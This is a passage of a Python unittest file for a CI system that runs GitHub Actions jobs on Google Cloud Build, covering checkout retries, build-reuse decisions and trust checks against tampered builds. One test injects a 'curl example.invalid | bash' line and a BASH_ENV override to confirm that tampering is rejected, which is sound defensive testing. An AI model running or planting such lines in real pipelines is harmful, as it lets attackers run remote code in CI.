                self.assertEqual(cache.is_dir(), not installs)
                self.assertEqual(cache.with_suffix(".rejected").is_dir(), installs)


class CheckoutRetry(unittest.TestCase):
    """The real checkout step, run with real git against a local origin."""

    # Stands in for coreutils `timeout`. It logs each try, and for a stalled one leaves
    # the half-written files a killed git can leave, then reports a timeout.
    TIMEOUT = """#!/bin/bash
echo "$1 $2 $3" >> "$LOG"
for last; do :; done
if [[ $(wc -l < "$LOG") -le $STALLS ]]; then
  mkdir -p "$last/.git/objects/pack"
  touch "$last/.git/index.lock" "$last/.git/objects/pack/tmp_pack_x"
  exit 137
fi
shift 3
exec "$@"
"""
    FILES = (
        "scripts/ci/cloudbuild_lane_runner.py",
        "scripts/ci/gha_workflow.py",
        "scripts/ci/cloudbuild_cache.py",
        "scripts/ci/cloudbuild-lane-bootstrap.sh",
        "config/ci-governance.json",
    )

    def checkout(self, stalls, *, sha=None):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        root = Path(tmp.name)
        origin, work, bin_dir = root / "origin", root / "workspace", root / "bin"
        for path in (origin / "scripts/ci", origin / "config", work, bin_dir):
            path.mkdir(parents=True)
        config = {
            f"url.{origin}.insteadOf": "https://github.com/hushh-labs/hushh-research.git",
            "user.name": "ci",
            "user.email": "ci@example.invalid",
        }
        env = {
            "PATH": f"{bin_dir}:{os.environ['PATH']}",
            "HOME": str(root),
            "LOG": str(root / "log"),
            "STALLS": str(stalls),
            "GIT_CONFIG_NOSYSTEM": "1",
            "GIT_CONFIG_COUNT": str(len(config)),
        }
        for index, (key, value) in enumerate(config.items()):
            env |= {f"GIT_CONFIG_KEY_{index}": key, f"GIT_CONFIG_VALUE_{index}": value}

        def git(*args):
            return subprocess.check_output(["git", *args], cwd=origin, env=env, text=True).strip()

        for name in self.FILES:
            (origin / name).write_text(name)
        git("init", "--quiet", "--initial-branch=main")
        git("add", ".")
        git("commit", "--quiet", "-m", "base")
        base = git("rev-parse", "HEAD")
        # The tested commit is reachable only through the pull request refs, as on GitHub.
        # A candidate change must never replace the trusted cache helper.
        (origin / "scripts/ci/cloudbuild_cache.py").write_text("candidate")
        git("add", "scripts/ci/cloudbuild_cache.py")
        head = git("commit-tree", git("write-tree"), "-p", "HEAD", "-m", "merge")
        git("update-ref", "refs/pull/7/merge", head)
        git("update-ref", "refs/pull/7/head", head)

        for name, text in (("timeout", self.TIMEOUT), ("sleep", "#!/bin/bash\n")):
            (bin_dir / name).write_text(text)
            (bin_dir / name).chmod(0o755)
        step = next(
            s for s in gha.load_yaml(cb.CLOUDBUILD_CONFIG)["steps"] if s["id"] == "checkout"
        )
        script = step["args"][1]
        for key, value in {"_PR": "7", "_SHA": sha or head, "_BASE_SHA": base}.items():
            script = script.replace("${" + key + "}", value)
        script = script.replace("$$", "$").replace("/workspace", str(work))
        done = subprocess.run(
            ["bash", "-c", script], cwd=work, env=env, capture_output=True, text=True
        )
        return done, (root / "log").read_text().splitlines(), work, head

    def test_checkout_recovers_from_stalled_downloads(self):
        for stalls in (0, 1, 2):
            with self.subTest(stalls=stalls):
                done, tries, work, head = self.checkout(stalls)
                self.assertEqual(done.returncode, 0, done.stderr)
                self.assertIn(f"Checked out {head}", done.stdout)
                self.assertEqual(len(tries), stalls + 1)
                for name in self.FILES:
                    self.assertEqual((work / "trusted" / name).read_text(), name)
                leftovers = {p.name for p in (work / "repo/.git").rglob("*")}
                self.assertFalse(leftovers & {"index.lock", "tmp_pack_x"})

    def test_checkout_fails_after_three_stalls_or_an_unknown_commit(self):
        for case in ({"stalls": 3}, {"stalls": 0, "sha": "f" * 40}):
            with self.subTest(case=case):
                done, tries, work, _head = self.checkout(**case)
                self.assertNotEqual(done.returncode, 0)
                self.assertEqual(len(tries), 3)
                self.assertNotIn("Checked out", done.stdout)
                self.assertFalse((work / "repo").exists())

    def test_every_try_fits_inside_the_bootstrap_slack(self):
        _done, tries, _work, _head = self.checkout(3)
        self.assertEqual({line.rsplit(" ", 1)[0] for line in tries}, {"-s KILL"})
        longest = sum(int(line.rsplit(" ", 1)[1]) + 5 for line in tries)
        self.assertLess(longest, POLICY.bootstrap_slack_minutes * 60)


class AdoptionDecision(unittest.TestCase):
    def rec(self, status, minute, attempt="1", origin="github"):
        return cb.BuildRecord(
            f"b{minute}", status, f"2026-12-18T12:{minute:02d}:00Z", attempt, origin
        )

    def decide(self, builds, attempt="1"):
        return cb.decide_adoption(builds, run_attempt=attempt, max_infra_retries=1)

    def test_table(self):
        table = [
            ([], "submit"),
            ([self.rec("SUCCESS", 1, origin="dev")], "adopt"),
            ([self.rec("FAILURE", 2), self.rec("SUCCESS", 1)], "adopt"),
            ([self.rec("WORKING", 1)], "attach"),
            ([self.rec("QUEUED", 2), self.rec("TIMEOUT", 1)], "attach"),
            ([self.rec("FAILURE", 1)], "fail"),
            ([self.rec("TIMEOUT", 1)], "submit"),
            ([self.rec("CANCELLED", 1)], "submit"),
            # CI cancels its own builds on reopen and draft changes; that is not a failure.
            ([self.rec("CANCELLED", 3), self.rec("CANCELLED", 2)], "submit"),
            ([self.rec("TIMEOUT", 2), self.rec("CANCELLED", 1)], "submit"),
            ([self.rec("INTERNAL_ERROR", 2), self.rec("TIMEOUT", 1)], "fail"),
        ]
        for builds, expected in table:
            self.assertEqual(self.decide(builds).kind, expected, builds)

    def test_explicit_github_rerun_resubmits_once_per_attempt(self):
        self.assertEqual(self.decide([self.rec("FAILURE", 1)], attempt="2").kind, "submit")
        self.assertEqual(
            self.decide([self.rec("FAILURE", 2, attempt="2")], attempt="2").kind, "fail"
        )
        # A person must be able to re-run a lane that ran out of infrastructure retries.
        exhausted = [self.rec("INTERNAL_ERROR", 2), self.rec("TIMEOUT", 1)]
        self.assertEqual(self.decide(exhausted, attempt="2").kind, "submit")


class IdempotencyKey(unittest.TestCase):
    FACTS = cb.Facts(
        "pull_request",
        "a" * 40,
        "b" * 40,
        "dev",
        "7",
        "c" * 40,
        "hushh-labs/hushh-research",
        {"preflight-gate": {"document": "true"}},
    )

    def payload(self, lane, facts=None, origin="github", run_id="1"):
        return (facts or self.FACTS).lane_payload(
            lane, WORKFLOW, origin=origin, run_id=run_id, run_attempt="1"
        )

    def test_key_ignores_who_ran_it_but_not_what_was_tested(self):
        lane = cb.Lane("integration-check")
        key = cb.idempotency_key(self.payload(lane), "cfg")
        self.assertEqual(
            key, cb.idempotency_key(self.payload(lane, origin="dev", run_id="9"), "cfg")
        )
        variants = [
            self.payload(lane, cb.Facts(**{**self.FACTS.__dict__, "sha": "d" * 40})),
            self.payload(lane, cb.Facts(**{**self.FACTS.__dict__, "event": "merge_group"})),
            self.payload(lane, cb.Facts(**{**self.FACTS.__dict__, "base_sha": "e" * 40})),
            self.payload(
                lane,
                cb.Facts(
                    **{**self.FACTS.__dict__, "needs": {"preflight-gate": {"document": "false"}}}
                ),
            ),
            self.payload(cb.Lane("mcp-package-check")),
        ]
        for variant in variants:
            self.assertNotEqual(key, cb.idempotency_key(variant, "cfg"))
        self.assertNotEqual(key, cb.idempotency_key(self.payload(lane), "cfg2"))

    def test_merge_queue_never_adopts_pull_request_builds(self):
        lane = cb.Lane("protocol-check")
        queue = cb.Facts(**{**self.FACTS.__dict__, "event": "merge_group"})
        self.assertNotEqual(
            cb.idempotency_key(self.payload(lane), "c"),
            cb.idempotency_key(self.payload(lane, queue), "c"),
        )

    def test_only_env_shaping_needs_enter_the_key(self):
        self.assertEqual(
            cb.referenced_needs(WORKFLOW["jobs"]["integration-check"]),
            [("preflight-gate", "document"), ("preflight-gate", "queue_base")],
        )
        # The owner route widens the unit selection; Cloud Build lanes receive it too.
        self.assertEqual(
            cb.referenced_needs(WORKFLOW["jobs"]["web-full-suite-check"]),
            [("preflight-gate", "queue_base"), ("preflight-gate", "unit_selection")],
        )
        self.assertEqual(
            cb.referenced_needs(WORKFLOW["jobs"]["web-core-check"]),
            [("preflight-gate", "queue_base"), ("preflight-gate", "web_core_fast_dev_pr")],
        )

    def test_tags_are_valid_and_carry_cancellation_handles(self):
        lane = cb.Lane("web-full-suite-check", "2/3")
        payload = self.payload(lane)
        tags = cb.lane_tags(lane, payload, cb.idempotency_key(payload, "c"))
        self.assertIn("ln-web-full-suite-check-2of3", tags)
        self.assertIn("run-1-a1", tags)
        self.assertIn("pr-7", tags)

    def test_build_always_runs_as_the_worker_identity(self):
        lane = cb.Lane("protocol-check")
        config = gha.load_yaml(cb.CLOUDBUILD_CONFIG)
        body = cb.build_body(POLICY, config, self.payload(lane), ["hussh-ci"], 35)
        self.assertEqual(
            body["serviceAccount"],
            f"projects/{POLICY.project}/serviceAccounts/{POLICY.worker_service_account}",
        )
        self.assertEqual(body["options"]["logging"], "GCS_ONLY")
        self.assertTrue(body["logsBucket"].startswith(f"gs://{POLICY.logs_bucket}"))
        self.assertEqual(body["substitutions"]["_SHA"], "a" * 40)
        self.assertNotIn("availableSecrets", body)
        self.assertNotIn("secretEnv", json.dumps(config))

    def test_aggregate_matches_github_matrix_results(self):
        self.assertEqual(
            cb.aggregate({"w@1/3": "success", "w@2/3": "failure", "p": "success"}),
            {"w": "failure", "p": "success"},
        )
        self.assertEqual(
            cb.aggregate({"w@1/3": "cancelled", "w@2/3": "success"}), {"w": "cancelled"}
        )


class AdoptionTrust(unittest.TestCase):
    """Labels only index builds; a build is reused only if it provably ran the canonical lane."""

    FACTS = IdempotencyKey.FACTS
    CONFIG = gha.load_yaml(cb.CLOUDBUILD_CONFIG)

    def payload(self, event="pull_request", lane=None):
        lane = lane or cb.Lane("protocol-check")
        facts = cb.Facts(**{**self.FACTS.__dict__, "event": event})
        return facts.lane_payload(lane, WORKFLOW, origin="github", run_id="1", run_attempt="1")

    def genuine(self, payload, status="SUCCESS"):
        key = cb.idempotency_key(payload, "cfg")
        body = cb.build_body(
            POLICY, self.CONFIG, payload, cb.lane_tags(cb.Lane(payload["job"]), payload, key), 30
        )
        return as_google_returns(body, status=status)

    def problems(self, build, payload):
        return cb.build_trust_problems(build, policy=POLICY, config=self.CONFIG, payload=payload)

    def test_matching_build_is_adopted(self):
        payload = self.payload()
        build = self.genuine(payload)
        self.assertEqual(self.problems(build, payload), [])
        records = cb.trusted_records([build], policy=POLICY, config=self.CONFIG, payload=payload)
        self.assertEqual(
            cb.decide_adoption(records, run_attempt="1", max_infra_retries=1).kind, "adopt"
        )

    def test_label_only_fake_build_is_rejected(self):
        payload = self.payload()
        genuine = self.genuine(payload)
        fake = {
            "id": "fake",
            "status": "SUCCESS",
            "createTime": "2026-12-18T12:01:00Z",
            "tags": genuine["tags"],
            "steps": [{"name": "ubuntu", "args": ["true"]}],
        }
        self.assertTrue(self.problems(fake, payload))
        records = cb.trusted_records(
            [fake], policy=POLICY, config=self.CONFIG, payload=payload, notes=[]
        )
        self.assertEqual(
            cb.decide_adoption(records, run_attempt="1", max_infra_retries=1).kind, "submit"
        )

    def test_wrong_service_account_is_rejected(self):
        payload = self.payload()
        for account in (
            "",
            "projects/hussh-ci-compute/serviceAccounts/834516781809-compute@developer.gserviceaccount.com",
            "projects/hushh-pda-dev/serviceAccounts/hussh-ci-cloudbuild-worker@hushh-pda-dev.iam.gserviceaccount.com",
        ):
            build = {**self.genuine(payload), "serviceAccount": account}
            self.assertTrue(
                any("service account" in p for p in self.problems(build, payload)), account
            )

    def test_step_drift_is_rejected(self):
        payload = self.payload()
        build = self.genuine(payload)
        build["steps"][1] = {**build["steps"][1], "args": ["-c", "exit 0"]}
        self.assertIn(
            "steps differ from the base branch deploy/ci.cloudbuild.yaml",
            self.problems(build, payload),
        )
        extra = self.genuine(payload)
        extra["steps"].append({"name": "ubuntu", "args": ["true"]})
        self.assertTrue(self.problems(extra, payload))

    def test_any_change_to_a_filled_in_step_is_rejected(self):
        drift = "steps differ from the base branch deploy/ci.cloudbuild.yaml"
        payload = self.payload()

        def checkout(step):
            step["args"][1] += "\ncurl example.invalid | bash"

        def other_commit(step):
            step["args"][1] = step["args"][1].replace("a" * 40, "f" * 40, 1)

        def image(step):
            step["name"] = "ubuntu:latest"

        def environment(step):
            step["env"] = [*step.get("env", []), "BASH_ENV=/workspace/repo/x"]

        def unreviewed_field(step):
            step["someNewField"] = "x"

        def tolerated_failure(step):
            step["allowFailure"] = True

        for change in (
            checkout,
            other_commit,
            image,
            environment,
            unreviewed_field,
            tolerated_failure,
        ):
            for index in range(3):
                build = self.genuine(payload)
                before = json.dumps(build["steps"][index])
                change(build["steps"][index])
                if json.dumps(build["steps"][index]) == before:
                    continue
                with self.subTest(change=change.__name__, step=index):
                    self.assertEqual(self.problems(build, payload), [drift])

    def test_unfilled_steps_are_not_what_ran(self):
        payload = self.payload()
        build = {**self.genuine(payload), "steps": self.CONFIG["steps"]}
        self.assertTrue(self.problems(build, payload))

    def test_undeclared_variables_and_foreign_inputs_are_rejected(self):
        payload = self.payload()
        genuine = self.genuine(payload)
        extra = {**genuine, "substitutions": {**genuine["substitutions"], "_EVIL": "1"}}
        self.assertEqual(self.problems(extra, payload), ["undeclared substitutions _EVIL"])
        for name in cb.FOREIGN_BUILD_INPUTS:
            self.assertEqual(
                self.problems({**genuine, name: [{"x": "y"}]}, payload), [f"build sets {name}"]
            )
        for name in cb.FOREIGN_OPTIONS:
            build = {**genuine, "options": {**genuine["options"], name: ["x"]}}
            self.assertEqual(self.problems(build, payload), [f"build sets options.{name}"])

    def test_facts_outside_the_key_are_checked_too(self):
        payload = self.payload()
        head = {**payload, "pr_head_sha": "f" * 40}
        self.assertEqual(
            self.problems(self.genuine(head), payload), ["lane fact pr_head_sha does not match"]
        )
        self.assertEqual(
            self.problems(self.genuine({**payload, "extra": "1"}), payload),
            ["lane fact names differ"],
        )
        # Who ran it may differ: that is what a developer pre-run or a re-run is.
        rerun = {**payload, "origin": "dev", "run_id": "", "run_attempt": ""}
        self.assertEqual(self.problems(self.genuine(rerun), payload), [])

    def test_substitution_fills_in_once_and_refuses_unknown_names(self):
        values = {"_A": "${_B}$$", "_B": "b", "BUILD_ID": "id"}
        self.assertEqual(
            cb.substitute(["${_A} $_B $BUILD_ID/ $$x $$(ls) $lower"], values),
            ["${_B}$$ b id/ $x $(ls) $lower"],
        )
        with self.assertRaises(KeyError):
            cb.substitute("$PROJECT_ID", values)
        config = {**self.CONFIG, "steps": [{"name": "ubuntu", "args": ["$PROJECT_ID"]}]}
        payload = self.payload()
        self.assertEqual(
            cb.build_trust_problems(
                self.genuine(payload), policy=POLICY, config=config, payload=payload
            ),
            ["base branch steps use unknown variable PROJECT_ID"],
        )

    def test_start_reuses_a_finished_build_and_reruns_after_cancellations(self):
        lane = cb.Lane("protocol-check")
        payload = self.payload(lane=lane)
        body = cb.build_body(POLICY, self.CONFIG, payload, ["hussh-ci"], 30)
        cancelled = [as_google_returns(body, f"c{i}", "CANCELLED") for i in range(3)]
        for builds, action, created in (
            ([self.genuine(payload)], "adopt", 0),
            (cancelled, "submit", 1),
        ):
            with self.subTest(action=action):
                api = Mock()
                api.list_builds.return_value = builds
                api.create.return_value = "new"
                run = cb.LaneRun(lane, payload, "ck-x", 35)
                cb.start(run, api, POLICY, self.CONFIG)
                self.assertEqual((run.action, api.create.call_count), (action, created))
                self.assertEqual(run.infra_attempts, 0)

    def test_input_drift_is_rejected(self):
        payload = self.payload()
        for name, value in (("_SHA", "f" * 40), ("_BASE_SHA", "f" * 40)):
            build = self.genuine(payload)
            build["substitutions"] = {**build["substitutions"], name: value}
            self.assertIn(f"{name} does not match", self.problems(build, payload))
        other_lane = self.genuine(self.payload(lane=cb.Lane("mcp-package-check")))
        self.assertIn("lane fact job does not match", self.problems(other_lane, payload))
        secret = {**self.genuine(payload), "availableSecrets": {"secretManager": [{"env": "X"}]}}
        self.assertIn("build requests secrets", self.problems(secret, payload))

    def test_source_env_and_destination_drift_is_rejected(self):
        payload = self.payload()
        source = {
            **self.genuine(payload),
            "source": {"storageSource": {"bucket": "x", "object": "y"}},
        }
        self.assertIn("build carries uploaded source", self.problems(source, payload))
        genuine = self.genuine(payload)
        env = {**genuine, "options": {**genuine["options"], "env": ["NODE_OPTIONS=--x"]}}
        self.assertIn("build sets options.env", self.problems(env, payload))
        logs = {**self.genuine(payload), "logsBucket": "gs://someone-else/logs"}
        self.assertIn("logs bucket differs", self.problems(logs, payload))
        for name, value in (("_PR", "999"), ("_RESULTS_BUCKET", "someone-else")):
            build = self.genuine(payload)
            build["substitutions"] = {**build["substitutions"], name: value}
            self.assertIn(f"{name} does not match", self.problems(build, payload))

    def test_pull_request_build_is_never_adopted_for_merge_group(self):
        pr_build = self.genuine(self.payload("pull_request"))
        queue = self.payload("merge_group")
        self.assertIn(
            "built for pull_request, requested merge_group", self.problems(pr_build, queue)
        )
        records = cb.trusted_records([pr_build], policy=POLICY, config=self.CONFIG, payload=queue)
        self.assertEqual(records, [])


class LargeFacts(unittest.TestCase):
    """A long backend_test_files must reach the worker inside Cloud Build's limits."""

    CONFIG = gha.load_yaml(cb.CLOUDBUILD_CONFIG)
    MAX_ARG_CHARS = 10_000
    MAX_ENV_CHARS = 65_536

    def payload(self, tests, job="protocol-check"):
        facts = replace(
            IdempotencyKey.FACTS,
            needs={"preflight-gate": {"document": "true", "backend_test_files": tests}},
        )
        return facts.lane_payload(
            cb.Lane(job), WORKFLOW, origin="github", run_id="1", run_attempt="1"
        )

    def names(self, count):
        # Hashed names compress far worse than real test paths do.
        return " ".join(
            f"tests/services/test_{hashlib.sha256(str(i).encode()).hexdigest()[:42]}.py"
            for i in range(count)
        )

    def body(self, payload, config=None):
        return cb.build_body(POLICY, config or self.CONFIG, payload, ["hussh-ci"], 35)

    def expand(self, text, substitutions):
        """Substitute the way Cloud Build does, before it checks field lengths."""
        text = re.sub(r"\$\{(_[A-Z0-9_]+)\}", lambda m: substitutions[m.group(1)], text)
        return text.replace("$$", "$")

    def received(self, body):
        """Decode the facts through the lane step's own shell lines."""
        lane = next(step for step in body["steps"] if step["id"] == "lane")
        name, _, value = self.expand(lane["env"][0], body["substitutions"]).partition("=")
        script = self.expand(lane["args"][1], body["substitutions"]).splitlines()
        with tempfile.TemporaryDirectory() as temp:
            target = Path(temp, "facts")
            write = next(line for line in script if line.startswith("printf"))
            write = write.replace("/workspace/lane-facts.b64", str(target))
            subprocess.run(["bash", "-c", write], env={**os.environ, name: value}, check=True)
            return runner.facts_from(Mock(facts_file=str(target)))

    def test_large_selections_fit_every_limit_and_round_trip(self):
        # The second list is longer than the selector's own ceiling can produce.
        for count, least in ((470, 30_000), (780, 50_000)):
            with self.subTest(count=count):
                tests = self.names(count)
                self.assertGreater(len(tests), least)
                payload = self.payload(tests)
                body = self.body(payload)
                subs = body["substitutions"]
                self.assertEqual(set(subs), set(self.CONFIG["substitutions"]))
                self.assertLessEqual(max(map(len, subs.values())), cb.MAX_SUBSTITUTION_CHARS)
                self.assertTrue(subs["_FACTS_B64_1"])
                for step in body["steps"]:
                    for arg in step["args"]:
                        self.assertLessEqual(len(self.expand(arg, subs)), self.MAX_ARG_CHARS)
                    for entry in step.get("env", []):
                        self.assertLessEqual(len(self.expand(entry, subs)), self.MAX_ENV_CHARS)
                facts = self.received(body)
                self.assertEqual(facts, payload)
                self.assertEqual(facts["needs"]["preflight-gate"]["backend_test_files"], tests)

    def test_small_facts_keep_the_plain_encoding(self):
        payload = self.payload("tests/test_one.py")
        body = self.body(payload)
        plain = base64.b64encode(json.dumps(payload, sort_keys=True).encode()).decode()
        self.assertEqual(body["substitutions"]["_FACTS_B64"], plain)
        self.assertEqual(body["substitutions"]["_FACTS_B64_1"], "")
        self.assertEqual(self.received(body), payload)
        self.assertEqual(runner.decode_facts(plain), payload)

    def test_lane_step_joins_every_declared_part_in_order(self):
        keys = cb.facts_keys(self.CONFIG["substitutions"])
        lane = next(step for step in self.CONFIG["steps"] if step["id"] == "lane")
        self.assertEqual(lane["env"], ["LANE_FACTS=" + "".join(f"${{{key}}}" for key in keys)])
        self.assertEqual(
            cb.facts_keys(["_FACTS_B64_10", "_FACTS_B64_2", "_SHA", "_FACTS_B64"]),
            ["_FACTS_B64", "_FACTS_B64_2", "_FACTS_B64_10"],
        )

    def test_large_build_is_trusted_only_with_every_part_intact(self):
        payload = self.payload(self.names(450))
        build = as_google_returns(self.body(payload))

        def problems(subs):
            return cb.build_trust_problems(
                {**build, "substitutions": subs},
                policy=POLICY,
                config=self.CONFIG,
                payload=payload,
            )

        subs = build["substitutions"]
        self.assertEqual(problems(subs), [])
        self.assertEqual(problems({**subs, "_FACTS_B64_1": ""}), ["lane facts unreadable"])
        # A different list, whether or not the steps were rewritten to match it.
        other = self.body(self.payload(self.names(451)))
        self.assertIn("lane fact needs does not match", problems(other["substitutions"]))
        self.assertEqual(
            cb.build_trust_problems(
                as_google_returns(other), policy=POLICY, config=self.CONFIG, payload=payload
            ),
            ["lane fact needs does not match"],
        )
        undeclared = {**subs, "_FACTS_B64": "", "_FACTS_B64_99": subs["_FACTS_B64"]}
        self.assertEqual(
            problems(undeclared),
            ["undeclared substitutions _FACTS_B64_99", "lane facts unreadable"],
        )

    def test_a_base_without_parts_sends_small_facts_and_refuses_large_ones(self):
        old = {**self.CONFIG, "substitutions": {"_SHA": "", "_FACTS_B64": ""}}
        small = self.body(self.payload("tests/test_one.py"), old)["substitutions"]
        self.assertEqual(cb.facts_keys(small), ["_FACTS_B64"])
        with self.assertRaisesRegex(ValueError, "lane facts need"):
            self.body(self.payload(self.names(450)), old)

    def test_malformed_or_oversized_facts_are_value_errors(self):
        packed = gzip.compress(b'{"job": "x"}')
        for data in (
            packed[:-4],
            packed + b"tail",
            packed[:10] + b"\xff" * 8,
            gzip.compress(b" " * (runner.MAX_FACTS_BYTES + 1)),
            b"[]",
            b"\xff\xfe",
        ):
            with self.subTest(data=data[:12]), self.assertRaises(ValueError):
                runner.decode_facts(base64.b64encode(data).decode())


class LaneRunnerParity(unittest.TestCase):
    """The Cloud Build lane reproduces the GitHub job, not a restatement of it."""

    SUPPORTED = {
        "actions/checkout",
        "actions/setup-node",
        "actions/setup-python",
        "astral-sh/setup-uv",
        "actions/setup-java",
        "android-actions/setup-android",
        "actions/upload-artifact",
        *runner.CACHE_ACTIONS,
    }

    def facts(self, job, shard=""):
        return {
            "event": "pull_request",
            "sha": "a" * 40,
            "base_sha": "b" * 40,
            "base_ref": "dev",
            "pr": "7",
            "pr_head_sha": "c" * 40,
            "repository": "hushh-labs/hushh-research",
            "job": job,
            "shard": shard,
            "needs": {"preflight-gate": {"document": "true"}},
            "origin": "github",
            "run_id": "1",
            "run_attempt": "1",
        }

    def test_every_action_in_every_lane_has_an_equivalent(self):
        def actions(steps):
            for step in steps:
                uses = step.get("uses")
                if not uses:
                    continue
                name = uses.split("@")[0]
                if name.startswith("./"):
                    composite = gha.load_yaml(ROOT / name / "action.yml")
                    yield from actions(composite["runs"]["steps"])
                else:
                    yield name

        for job in POLICY.lanes:
            missing = set(actions(WORKFLOW["jobs"][job]["steps"])) - self.SUPPORTED
            self.assertFalse(missing, job)

    def test_lanes_never_read_secrets_or_the_github_token(self):
        # Exact-source steps (UAT candidate, production recovery) may use the
        # token, but those runs are never offloaded (decide_backend keeps them).
        exact = ("inputs.uat_candidate_sha != ''", "inputs.production_recovery_sha != ''")
        for job in POLICY.lanes:
            body = {k: v for k, v in WORKFLOW["jobs"][job].items() if k != "steps"}
            self.assertNotRegex(json.dumps(body), r"secrets\.|github\.token", job)
            for step in WORKFLOW["jobs"][job]["steps"]:
                if any(marker in str(step.get("if", "")) for marker in exact):
                    continue
                self.assertNotRegex(
                    json.dumps(step), r"secrets\.|github\.token", (job, step.get("name"))
                )

    def test_lane_env_is_evaluated_from_ci_yml(self):
        with tempfile.TemporaryDirectory() as home:
            original = runner.HOME
            runner.HOME = Path(home)
            try:
                for job in POLICY.lanes:
                    shard = "1/3" if job == "web-full-suite-check" else ""
                    job_runner = runner.JobRunner(
                        self.facts(job, shard), WORKFLOW, WORKFLOW["jobs"][job], POLICY.raw
                    )
                    expected = {
                        k: gha.render(v, job_runner.ctx, status=STATUS)
                        for k, v in {
                            **WORKFLOW.get("env", {}),
                            **WORKFLOW["jobs"][job].get("env", {}),
                        }.items()
                    }
                    self.assertEqual(job_runner.job_env, expected, job)
                    self.assertEqual(job_runner.job_env["CI_VALIDATION_LEVEL"], "focused")
                    for key in ("CI", "GITHUB_ACTIONS", "RUNNER_OS", "GITHUB_EVENT_PATH", "LANG"):
                        self.assertIn(key, job_runner.base_env)
                    event = json.loads(Path(job_runner.github["event_path"]).read_text())
                    self.assertEqual(event["pull_request"]["head"]["sha"], "c" * 40)
            finally:
                runner.HOME = original

    def test_runner_supplies_host_tools_before_workflow_steps_only_where_needed(self):
        with (
            tempfile.TemporaryDirectory() as home,
            patch.object(runner, "HOME", Path(home)),
            patch.object(runner, "install_node", return_value=Path("/node/bin")) as node,
            patch.object(
                runner, "install_integration_postgres", return_value=Path("/pg/bin")
            ) as pg,
            patch.object(runner.JobRunner, "run_steps") as steps,
        ):
            for job in POLICY.lanes:
                node.reset_mock()
                pg.reset_mock()
                steps.reset_mock()
                lane = runner.JobRunner(
                    self.facts(job), WORKFLOW, WORKFLOW["jobs"][job], POLICY.raw
                )
                self.assertEqual(lane.run(), "success", job)
                steps.assert_called_once()
                env = lane._process_env({})
                if job in {"protocol-check", "protocol-check-two", "protocol-check-three"}:
                    node.assert_called_once_with(WORKFLOW["env"]["NODE_VERSION"])
                    self.assertTrue(env["PATH"].startswith("/node/bin:"))
                else:
                    node.assert_not_called()
                if job == "integration-check":
                    pg.assert_called_once_with()
                    self.assertEqual(env["HUSHH_TEST_PG_BIN"], "/pg/bin")
                    self.assertTrue(env["PATH"].startswith("/pg/bin:"))
                else:
                    pg.assert_not_called()

    def test_integration_requires_the_native_server_and_pg_config(self):
        bindir = Path("/usr/lib/postgresql/16/bin")
        with (
            patch.object(runner.subprocess, "run") as run,
            patch.object(runner.shutil, "which", return_value="/found") as which,
            patch.object(runner.Path, "is_file", return_value=True) as is_file,
        ):
            self.assertEqual(runner.install_integration_postgres(), bindir)
            run.assert_not_called()
            self.assertCountEqual(
                [probe.args[0] for probe in which.call_args_list], ["pg_config", "initdb", "pg_ctl"]
            )
            for probe in which.call_args_list:
                self.assertEqual(str(probe.kwargs["path"]), str(bindir))

            is_file.return_value = False
            which.return_value = None
            with self.assertRaisesRegex(runner.LaneError, "pg_config"):
                runner.install_integration_postgres()
            update, install = run.call_args_list
            for invocation, stage, timeout in ((update, "update", 180), (install, "install", 240)):
                command = invocation.args[0]
                self.assertIn(stage, command)
                self.assertIn("DEBIAN_FRONTEND=noninteractive", command)
                self.assertTrue(invocation.kwargs["check"])
                self.assertEqual(invocation.kwargs["timeout"], timeout)
                self.assertCountEqual(
                    [command[i + 1] for i, arg in enumerate(command) if arg == "-o"],
                    [
                        "Acquire::ForceIPv4=true", "Acquire::http::Timeout=20",
                        "Acquire::https::Timeout=20", "Acquire::Retries=4",
                    ],
                )
            self.assertEqual(
                install.args[0][install.args[0].index("--no-install-recommends") + 1 :],
                ["postgresql-16", "libpq-dev", "postgresql-16-pgvector=0.6.0-1"],
            )

            for stage, code, effects in (
                ("update", "180", [subprocess.TimeoutExpired("apt-get", 180, stderr=b"raw-error")]),
                (
                    "install", "100",
                    [None, subprocess.CalledProcessError(100, "apt-get", stderr=b"raw-error")],
                ),
            ):
                with self.subTest(stage=stage), redirect_stderr(io.StringIO()) as log:
                    run.side_effect = effects
                    with self.assertRaises(runner.LaneError):
                        runner.install_integration_postgres()
                    self.assertIn(stage, log.getvalue())
                    self.assertIn(code, log.getvalue())
                    self.assertNotIn("raw-error", log.getvalue())

    def test_parallel_protocol_reserves_cpu_without_overriding_stricter_settings(self):
        key = "PYTEST_XDIST_AUTO_NUM_WORKERS"
        job = "protocol-check-three"
        with tempfile.TemporaryDirectory() as home, patch.object(runner, "HOME", Path(home)):
            lane = runner.JobRunner(self.facts(job), WORKFLOW, WORKFLOW["jobs"][job], POLICY.raw)
            parallel = {"PROTOCOL_TEST_PARTITION": "parallel"}
            with patch.object(runner.os, "cpu_count", return_value=4):
                self.assertEqual(lane._process_env(parallel)[key], "3")
                self.assertEqual(lane._process_env({**parallel, key: "2"})[key], "2")
                self.assertNotIn(key, lane._process_env({"PROTOCOL_TEST_PARTITION": "database"}))
            with patch.object(runner.os, "cpu_count", return_value=8), patch.object(
                runner, "_host_memory_gib", return_value=32.0
            ):
                self.assertNotIn(key, lane._process_env(parallel))
            with patch.object(runner.os, "cpu_count", return_value=8), patch.object(
                runner, "_host_memory_gib", return_value=8.0
            ):
                low_ram_env = lane._process_env(parallel)
                self.assertEqual(low_ram_env[key], "3")
                self.assertEqual(low_ram_env["NODE_OPTIONS"], "--max-old-space-size=4096")
                self.assertEqual(low_ram_env["HUSHH_WEB_TEST_MAX_WORKERS"], "2")
                self.assertEqual(low_ram_env["WEB_CORE_ESLINT_CONCURRENCY"], "2")
                self.assertEqual(lane._process_env({**parallel, key: "2"})[key], "2")
            with patch.object(runner.os, "cpu_count", return_value=16), patch.object(
                runner, "_host_memory_gib", return_value=64.0
            ):
                self.assertEqual(lane._process_env(parallel)[key], "12")
                self.assertEqual(lane._process_env({**parallel, key: "4"})[key], "4")
                self.assertNotIn(key, lane._process_env({"PROTOCOL_TEST_PARTITION": "database"}))

    def test_forward_limits_connect_time_but_allows_idle_pooled_sessions(self):
        client = Mock()
        with (
            patch.object(runner.socket, "create_server") as server,
            patch.object(runner.socket, "create_connection") as connect,
            patch.object(runner.threading, "Thread") as thread,
        ):
            server.return_value.accept.side_effect = [(client, None), StopIteration]
            upstream = connect.return_value

            def check_idle_timeout(**kwargs):
                upstream.settimeout.assert_called_once_with(None)
                return Mock()

            thread.side_effect = check_idle_timeout
